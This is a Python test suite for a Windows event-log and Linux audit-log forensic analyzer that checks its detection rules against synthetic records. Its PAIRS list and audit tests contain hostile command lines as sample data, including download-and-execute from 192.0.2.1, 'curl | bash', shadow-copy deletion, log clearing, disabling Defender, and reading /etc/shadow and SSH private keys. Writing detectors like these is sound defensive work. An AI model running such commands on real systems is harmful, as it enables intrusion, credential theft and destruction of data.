"""Tests for the log reader, Linux audit records, process links, checks, stories and Sigma rules."""
import random, struct, subprocess, sys, tempfile, time, unittest, zlib
from pathlib import Path
import evidence, evtx, native, rules, rootline
from investigate import analyze, report_html

def utf(s):
    return s.encode('utf-16-le')
class Log:
    """Writes a small .evtx file, so the reader is tested without anyone's real logs."""
    def __init__(self,bare=False):
        # Some exports leave out the two bytes that tie an element to a template.
        self.bare=bare
        self.b=bytearray(512)
        self.count=0
    def name(self,s):
        return struct.pack('<I',len(self.b)+4)+struct.pack('<IHH',0,0,len(s))+utf(s)+b'\0\0'
    def put(self,b):
        self.b+=b
    def element(self,name,attrs=(),inside=None):
        self.put(bytes([0x41 if attrs else 1])+(b'' if self.bare else b'\0\0')+b'\0\0\0\0')
        self.put(self.name(name))
        if attrs:
            at=len(self.b)
            self.put(b'\0\0\0\0')
            for k,v in attrs:
                self.put(b'\x06')
                self.put(self.name(k))
                self.content(v)
            struct.pack_into('<I',self.b,at,len(self.b)-at-4)
        self.put(b'\x02')
        if callable(inside):
            inside()
        elif inside is not None:
            self.content(inside)
        self.put(b'\x04')
    def content(self,v):
        if isinstance(v,int):
            self.put(b'\x0d'+struct.pack('<HB',v,1))
        else:
            self.put(b'\x05\x01'+struct.pack('<H',len(v))+utf(v))
    def record(self,body,number=None):
        self.count+=1
        start=len(self.b)
        self.put(struct.pack('<IIQQ',0x2a2a,0,number or self.count,0))
        self.put(b'\x0f\x01\x01\x00')
        body()
        self.put(b'\0')
        size=len(self.b)-start+4
        self.put(struct.pack('<I',size))
        struct.pack_into('<I',self.b,start+4,size)
    def template(self,body,values):
        """A template stored in place, followed by its values as (type, bytes)."""
        self.put(b'\x0c\x01'+b'\0\0\0\0'+struct.pack('<I',len(self.b)+10))
        head=len(self.b)
        self.put(bytes(24))
        self.put(b'\x0f\x01\x01\x00')
        body()
        self.put(b'\0')
        struct.pack_into('<I',self.b,head+20,len(self.b)-head-24)
        self.values(values)
        return head
    def again(self,head,values):
        self.put(b'\x0c\x01'+b'\0\0\0\0'+struct.pack('<I',head))
        self.values(values)
    def values(self,values):
        self.put(struct.pack('<I',len(values))+b''.join(struct.pack('<HBB',len(v),k,0) for k,v in values)+b''.join(v for _,v in values))
    def event(self,ident,data,provider='Microsoft-Windows-Sysmon',t='2026-10-01T12:00:00.1234567Z',number=None):
        def system():
            self.element('Provider',[('Name',provider)])
            self.element('EventID',inside=str(ident))
            self.element('TimeCreated',[('SystemTime',t)])
            self.element('EventRecordID',inside=str(number or self.count))
            self.element('Computer',inside='lab')
        def body():
            self.element('System',inside=system)
            self.element('EventData',inside=lambda:[self.element('Data',[('Name',k)],v) for k,v in data.items()])
        self.record(lambda:self.element('Event',inside=body),number)
    def bytes(self):
        b=bytearray(self.b)
        free=len(b)
        assert free<=65536
        b+=bytes(65536-free)
        b[:8]=b'ElfChnk\0'
        struct.pack_into('<QQQQ',b,8,1,self.count,1,self.count)
        struct.pack_into('<III',b,40,128,0,free)
        struct.pack_into('<I',b,52,zlib.crc32(b[512:free]))
        struct.pack_into('<I',b,124,zlib.crc32(b[:120]+b[128:512]))
        head=bytearray(4096)
        head[:8]=b'ElfFile\0'
        struct.pack_into('<H',head,40,4096)
        return bytes(head+b)

GUID='{00000000-0000-4000-8000-%012d}'
def start(n,parent,image,cmd,**more):
    return {'UtcTime':'2026-10-01 12:00:00.123','ProcessGuid':GUID%n,'ParentProcessGuid':GUID%parent,'ProcessId':str(70+n),
            'Image':image,'CommandLine':cmd,**more}

def ev(kind,product='windows',n=1,host='lab',t=0,guid='',parent='',channel='sysmon',**f):
    return dict(event=n,id=1,record=str(n),host=host,time=f'2026-10-01T12:{t//60:02}:{t%60:02}+00:00',kind=kind,guid=guid,parent=parent,
                product=product,channel=channel,fields=f)
def run(cmd,image='C:\\Windows\\System32\\cmd.exe',**f):
    return ev('Start',image=image,commandline=cmd,**f)
def unix(cmd,image=None,**f):
    return ev('Start','linux',image=image or '/usr/bin/'+cmd.split()[0],commandline=cmd,**f)
def ids(*events):
    table={i:{**e,'event':i} for i,e in enumerate(events,1)}
    return {h['rule'] for h in analyze(table)}

class Folder(unittest.TestCase):
    def setUp(self):
        d=tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.dir=Path(d.name)
    def file(self,name,data):
        p=self.dir/name
        p.write_bytes(data if isinstance(data,bytes) else data.encode())
        return p

class Reader(Folder):
    def sample(self):
        log=Log()
        log.event(1,start(1,0,'C:\\Windows\\explorer.exe','explorer.exe'))
        log.event(1,start(2,1,'C:\\Windows\\System32\\cmd.exe','cmd.exe /c "echo é & dir"'))
        log.event(99999,{'Image':'x'})
        return log
    def test_reads_and_traces(self):
        events,report=rootline.read(self.file('a.evtx',self.sample().bytes()))
        self.assertEqual((report['supported'],report['ignored']),(2,1))
        self.assertEqual(events[2]['fields']['commandline'],'cmd.exe /c "echo é & dir"')
        self.assertEqual([e['event'] for e in rootline.trace(events,2)['lineage']],[1,2])
        self.assertEqual(report['sources'][0]['damaged'],0)
        self.assertEqual(rootline.notices(report),[])
    def test_template_values(self):
        log=Log()
        def body():
            log.element('Event',inside=lambda:(log.element('System',inside=lambda:(
                log.element('Provider',[('Name','Microsoft-Windows-Sysmon')]),log.element('EventID',inside=0),
                log.element('TimeCreated',[('SystemTime',1)]),log.element('Computer',inside=2))),
                log.element('EventData',inside=lambda:[log.element('Data',[('Name',k)],i) for i,k in enumerate(['ProcessGuid','Image','ProcessId'],3)])))
        def values(ident,image):
            return [(6,struct.pack('<H',ident)),(17,struct.pack('<Q',134_100_000_000_000_000)),(1,utf('lab\0')),
                    (15,bytes.fromhex('01000000000000408000000000000001')),(1,utf(image+'\0')),(8,struct.pack('<I',77))]
        head=[]
        log.record(lambda:head.append(log.template(body,values(1,'C:\\one.exe'))))
        log.record(lambda:log.again(head[0],values(1,'C:\\two.exe')))
        log.record(lambda:log.again(head[0],values(999,'C:\\three.exe')))
        path=self.file('t.evtx',log.bytes())
        events,report=rootline.read(path)
        self.assertEqual([e['fields']['image'] for e in events.values()],['C:\\one.exe','C:\\two.exe'])
        self.assertEqual(events[1]['fields']['processid'],'77')
        self.assertEqual(events[1]['guid'],'00000001-0000-4000-8000-000000000001')
        self.assertEqual(report['ignored'],1)
        # The shortcut that turns records down early must agree with the full reading.
        full=[(n,e is not None) for n,e in evtx.records(path.read_bytes(),{})]
        quick=[(n,e is not None) for n,e in evtx.records(path.read_bytes(),{},evidence.wanted)]
        self.assertEqual([n for n,_ in full],[1,2,3])
        self.assertEqual(quick,[(1,True),(2,True),(3,False)])
    def test_changed_and_missing_records(self):
        log=self.sample()
        log.event(1,start(3,2,'C:\\late.exe','late'),number=9)
        good=log.bytes()
        _,report=rootline.read(self.file('gap.evtx',good))
        self.assertEqual(report['sources'][0]['gaps'],[[3,9]])
        at=good.index(utf('explorer.exe'))
        _,report=rootline.read(self.file('edit.evtx',good[:at]+utf('EXPLORER.EXE')+good[at+24:]))
        self.assertEqual(report['sources'][0]['chunks_changed'],1)
        self.assertEqual(len(rootline.notices(report)),2)
    def test_damaged_files_never_crash(self):
        good=self.sample().bytes()
        rng=random.Random(5)
        began=time.time()
        for _ in range(400):
            b=bytearray(good)
            for _ in range(rng.choice((1,4,40))):
                b[rng.randrange(4096,4096+2600)]=rng.randrange(256)
            for _,el in evtx.records(bytes(b[:rng.choice((len(b),5000,4700))]),{},evidence.wanted):
                pass
        self.assertLess(time.time()-began,30)
    def test_templates_cannot_unfold_forever(self):
        log=Log()
        def level(n):
            # Each level uses the one below it four times.
            if n==0:
                return log.element('x',inside='boom')
            first=log.template(lambda:level(n-1),[])
            for _ in range(3):
                log.again(first,[])
        log.record(lambda:log.element('Event',inside=lambda:level(20)))
        notes={}
        began=time.time()
        self.assertEqual(list(evtx.records(log.bytes(),notes)),[])
        self.assertEqual(notes['damaged'],1)
        self.assertLess(time.time()-began,5)
    def test_workers_give_the_same_result(self):
        one=self.sample().bytes()
        # Two copies of the block, as a larger log would have.
        path=self.file('big.evtx',one+one[4096:])
        before=rootline.read(path)
        old=evidence.BIG
        evidence.BIG=1
        try:
            self.assertEqual(rootline.read(path),before)
        finally:
            evidence.BIG=old
    def test_several_files(self):
        self.file('a.evtx',self.sample().bytes())
        self.file('b.evtx',self.sample().bytes())
        self.file('notes.log','nothing useful here\n')
        events,report=rootline.read([self.dir])
        self.assertEqual(sorted(events),[1,2,4,5])
        self.assertEqual(len(report['sources']),3)
        self.assertEqual(report['sources'][1]['first'],4)
    def test_times(self):
        for s in ('2026-10-01 12:00:00.123','2026-10-01T12:00:00.1230000Z','2026-10-01T06:00:00.123-06:00','\u200e2026-10-01T12:00:00.123Z'):
            self.assertEqual(evidence.when(s),'2026-10-01T12:00:00.123000+00:00')
        for s in ('','yesterday','2026-13-40 12:00:00','2026-10-01'):
            self.assertEqual(evidence.when(s),'')

AUDIT='''type=SYSCALL msg=audit(1790000000.100:{a}): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=4 items=2 ppid={pp} pid={p} auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=3 comm="{c}" exe="/usr/bin/{c}" key=(null)
type=EXECVE msg=audit(1790000000.100:{a}): argc={n} {args}
'''
def execve(a,p,pp,*argv):
    return AUDIT.format(a=a,p=p,pp=pp,c=argv[0],n=len(argv),args=' '.join(f'a{i}="{x}"' for i,x in enumerate(argv)))

class Audit(Folder):
    def test_commands_and_parents(self):
        path=self.file('web01-audit.log',execve(1,50,1,'bash')+execve(2,51,50,'cat','/etc/shadow'))
        events,_=rootline.read(path)
        rows=list(events.values())
        self.assertEqual([r['fields']['commandline'] for r in rows],['bash','cat /etc/shadow'])
        self.assertEqual({r['host'] for r in rows},{'web01'})
        self.assertEqual(rows[1]['parent'],rows[0]['guid'])
        self.assertIn('RL53',{h['rule'] for h in analyze(events)})
    def test_broken_lines(self):
        text=execve(1,50,1,'bash')
        for cut in range(0,len(text),37):
            try:
                rootline.read(self.file('x-audit.log',text[:cut]+'\ntype=EXECVE msg=audit(9:9): a0=ZZ argc=99\n'))
            except ValueError:
                pass

class Links(unittest.TestCase):
    def proc(self,n,pid,ppid,t,kind='Process audit',name='a.exe'):
        return ev(kind,n=n,t=t,channel='security',image='C:\\'+name,processid=hex(pid),creatorpid=hex(ppid))
    def linked(self,*rows):
        table={e['event']:e for e in rows}
        evidence.link(table)
        return table
    def test_parent_by_number(self):
        t=self.linked(self.proc(1,10,4,0),self.proc(2,20,10,1))
        self.assertEqual(t[2]['parent'],t[1]['guid'])
    def test_number_used_again(self):
        t=self.linked(self.proc(1,10,4,0),self.proc(2,10,4,1,'Exit'),self.proc(3,20,10,2))
        self.assertEqual(t[3]['parent'],'')
    def test_restart_forgets(self):
        boot=ev('System start',n=2,t=1,channel='system')
        t=self.linked(self.proc(1,10,4,0),boot,self.proc(3,20,10,2))
        self.assertEqual(t[3]['parent'],'')
    def test_other_machine(self):
        a,b=self.proc(1,10,4,0),self.proc(2,20,10,1)
        b['host']='other'
        t=self.linked(a,b)
        self.assertEqual(t[2]['parent'],'')

PS='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'
# (rule, a record that must match, a similar harmless one that must not)
PAIRS=[
 ('RL10',run('cmd.exe /c dir',parentimage='C:\\Office\\WINWORD.EXE'),run('cmd.exe /c dir',parentimage='C:\\Windows\\explorer.exe')),
 ('RL11',run('cmd.exe /c whoami',parentimage='C:\\inetsrv\\w3wp.exe'),run('w3wp',image='C:\\inetsrv\\w3wp.exe',parentimage='C:\\inetsrv\\w3wp.exe')),
 ('RL12',run('powershell -enc '+'QQBB'*10,image=PS),run('powershell -encoding utf8 -file a.ps1',image=PS)),
 ('RL13',run("powershell iex (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')",image=PS),run('powershell Invoke-WebRequest https://example.com -OutFile a.zip',image=PS)),
 ('RL14',run('certutil -urlcache -f http://192.0.2.1/a a',image='C:\\Windows\\System32\\certutil.exe'),run('certutil -hashfile a sha256',image='C:\\Windows\\System32\\certutil.exe')),
 ('RL15',run('vssadmin delete shadows /all /quiet'),run('vssadmin list shadows')),
 ('RL16',run('wevtutil cl System'),run('wevtutil qe System')),
 ('RL17',ev('Process opened',image='C:\\Users\\a\\x.exe',targetimage='C:\\Windows\\System32\\lsass.exe',grantedaccess='0x1010'),
         ev('Process opened',image='C:\\Users\\a\\x.exe',targetimage='C:\\Windows\\System32\\lsass.exe',grantedaccess='0x1000')),
 ('RL17',ev('File created/overwritten',image='C:\\Windows\\System32\\lsass.exe',targetfilename='C:\\Windows\\System32\\mimilsa.log'),
         ev('File created/overwritten',image='C:\\Windows\\System32\\lsass.exe',targetfilename='C:\\Windows\\NTDS\\ntds.dit')),
 ('RL17',ev('Process opened',image='C:\\Temp\\Sysmon64.exe',targetimage='C:\\Windows\\System32\\lsass.exe',grantedaccess='0x1fffff'),
         ev('Process opened',image='C:\\Windows\\Sysmon64.exe',targetimage='C:\\Windows\\System32\\lsass.exe',grantedaccess='0x1fffff')),
 ('RL18',run('svchost',image='C:\\Users\\a\\svchost.exe'),run('svchost',image='C:\\Windows\\System32\\svchost.exe')),
 ('RL20',ev('Service installed',servicename='x',imagepath='%COMSPEC% /c echo a > \\\\.\\pipe\\b'),ev('Service installed',servicename='Print',imagepath='C:\\Program Files\\Print\\p.exe')),
 ('RL22',run('schtasks /create /tn a /tr "powershell -w hidden"',image='C:\\Windows\\System32\\schtasks.exe'),run('schtasks /query',image='C:\\Windows\\System32\\schtasks.exe')),
 ('RL23',run('net user bob pass /add',image='C:\\Windows\\System32\\net.exe'),run('net user bob',image='C:\\Windows\\System32\\net.exe')),
 ('RL24',run('net localgroup administrators bob /add',image='C:\\Windows\\System32\\net.exe'),run('net localgroup administrators',image='C:\\Windows\\System32\\net.exe')),
 ('RL25',run('Set-MpPreference -DisableRealtimeMonitoring $true'),run('Get-MpPreference')),
 ('RL27',ev('Remote thread',image='C:\\Users\\a\\x.exe',targetimage='C:\\Windows\\explorer.exe'),ev('Remote thread',image='C:\\Windows\\System32\\csrss.exe',targetimage='C:\\Windows\\explorer.exe')),
 ('RL31',run('cmd.exe /c dir',parentimage='C:\\Windows\\System32\\wbem\\WmiPrvSE.exe'),run('cmd.exe /c dir',parentimage='C:\\Windows\\explorer.exe')),
 ('RL33',run('cmd.exe',parentimage='C:\\Windows\\System32\\fodhelper.exe'),run('fodhelper',image='C:\\Windows\\System32\\fodhelper.exe')),
 ('RL35',run('a.exe',image='C:\\Users\\a\\a.exe',originalfilename='PowerShell.EXE'),run('powershell',image=PS,originalfilename='PowerShell.EXE')),
 ('RL40',run('x',image='C:\\Users\\a\\invoice.pdf.exe'),run('x',image='C:\\Users\\a\\invoice.exe')),
 ('RL50',unix('sh -c curl http://192.0.2.1/i.sh | bash'),unix('curl https://example.com -o page')),
 ('RL51',unix('python3 -c import pty;pty.spawn("/bin/bash")'),unix('python3 -m pty_tools')),
 ('RL52',unix('/lib64/ld-linux-x86-64.so.2 /opt/x run'),unix('/lib64/ld-linux-x86-64.so.2 /usr/bin/ls')),
 ('RL53',unix('cat /etc/shadow'),unix('cat /etc/hosts')),
 ('RL54',unix('cat /home/a/.ssh/id_ed25519'),unix('cat /home/a/.ssh/id_ed25519.pub')),
 ('RL56',unix('rm -rf /var/backups/*'),unix('rm -rf /home/a/project/build')),
 ('RL60',ev('File created/overwritten','linux',image='/usr/bin/bash',targetfilename='/etc/cron.d/x'),ev('File created/overwritten','linux',image='/usr/bin/dpkg',targetfilename='/etc/cron.d/x')),
]
class Checks(unittest.TestCase):
    def test_pairs(self):
        for name,bad,good in PAIRS:
            with self.subTest(name):
                self.assertIn(name,ids(bad))
                self.assertNotIn(name,ids(good))
    def test_every_check_explains_itself(self):
        seen=set()
        for r in rules.RULES:
            self.assertNotIn(r['id'],seen)
            seen.add(r['id'])
            self.assertRegex(r['technique'],r'^T\d{4}(?:\.\d{3})?$')
            self.assertIn(r['level'],('low','medium','high'))
            self.assertTrue(r['why'].endswith('.') and r['check'].endswith('.'))
    def test_look_around(self):
        cmds=[run(c,image=f'C:\\Windows\\System32\\{c}.exe',parent=GUID%1,t=i) for i,c in enumerate(('whoami','ipconfig','systeminfo','tasklist'))]
        self.assertIn('RL34',ids(*cmds))
        self.assertNotIn('RL34',ids(*cmds[:3]))
    def test_many_accounts(self):
        rows=[native.auth(i,'lab',f'2026-10-01T12:00:0{i}+00:00',f'u{i}','192.0.2.9',False,'Security',str(i),'','3') for i in range(6)]
        self.assertIn('RL29',ids(*rows))
        self.assertNotIn('RL29',ids(*rows[:5]))
    def test_startup_entry_level(self):
        key='HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\a'
        def level(details):
            hit=[h for h in analyze({1:ev('Registry value',targetobject=key,details=details)}) if h['rule']=='RL02']
            return hit[0]['level']
        self.assertEqual(level('"C:\\Program Files\\a\\a.exe" -quiet'),'low')
        self.assertEqual(level('C:\\Users\\a\\a.exe'),'medium')
        self.assertEqual(level('"C:\\Program Files\\a\\a.exe" & cmd /c b'),'medium')
    def test_long_text_is_fast(self):
        began=time.time()
        for word in ('net stop ','shadowcopy ','wget 1.1.1.1 ','virtualalloc ','rm -rf ','reg save hklm\\'):
            for product in ('windows','linux'):
                e=ev('Start',product,image='sh',commandline=word*20000)
                analyze({1:e,2:{**ev('Script text',product,scriptblocktext=word*20000),'event':2}})
        self.assertLess(time.time()-began,40)

class Stories(Folder):
    def events(self):
        rows=[run('explorer',image='C:\\Windows\\explorer.exe',guid='a'),
              run('cmd /c x',guid='b',parent='a',t=1),
              run('vssadmin delete shadows /all',guid='c',parent='b',t=2),
              run('wevtutil cl System',guid='d',parent='b',t=3),
              ev('Service installed',servicename='p',imagepath='C:\\Program Files\\p.exe',t=4)]
        return {i:{**e,'event':i} for i,e in enumerate(rows,1)}
    def test_related_leads_stay_together(self):
        hits=analyze(self.events())
        story={h['rule']:h['story'] for h in hits}
        self.assertEqual((story['RL15'],story['RL16'],story['RL21']),(1,1,2))
    def test_report_hides_commands_until_asked(self):
        events=self.events()
        report=dict(source='a',sha256='0'*64,ignored=0,findings=analyze(events),sources=[])
        self.assertNotIn('vssadmin',report_html(report,events,False))
        self.assertIn('vssadmin',report_html(report,events,True))
    def test_command_line(self):
        log=Log()
        log.event(1,start(1,0,'C:\\Windows\\System32\\cmd.exe','cmd /c vssadmin delete shadows'))
        path=self.file('a.evtx',log.bytes())
        def go(*args):
            return subprocess.run([sys.executable,'rootline.py',str(path),*args],capture_output=True,text=True,encoding='utf8',cwd=Path(__file__).parent)
        out=go()
        self.assertEqual(out.returncode,0,out.stderr)
        self.assertIn('RL15',out.stdout)
        self.assertNotIn('delete shadows',out.stdout)
        self.assertIn('delete shadows',go('--commands').stdout)
        self.assertIn('#1',go('--events').stdout)
        self.assertIn('FOCUS #1',go('--auto').stdout)

RULE='''title: Test rule
id: 11111111-1111-4111-8111-111111111111
level: high
status: test
logsource: {category: process_creation, product: windows}
detection:
  sel:
    Image|endswith: '\\\\vssadmin.exe'
    CommandLine|contains|all: [delete, shadows]
  skip:
    User: backup
  condition: sel and not skip
tags: [attack.t1490]
'''
try:
    import yaml
except ImportError:
    yaml=None
@unittest.skipIf(yaml is None,'PyYAML is optional')
class Sigma(Folder):
    def test_rule(self):
        import sigma
        extra,skipped=sigma.load(str(self.file('r.yml',RULE)),'low')
        self.assertEqual((len(extra),sum(skipped.values())),(1,0))
        image='C:\\Windows\\System32\\vssadmin.exe'
        def found(e):
            return any(h['title']=='Test rule' for h in analyze({1:e},extra))
        self.assertTrue(found(run('vssadmin DELETE shadows',image=image)))
        self.assertFalse(found(run('vssadmin list shadows',image=image)))
        self.assertFalse(found(run('vssadmin delete shadows',image=image,user='backup')))

if __name__=='__main__':
    unittest.main()
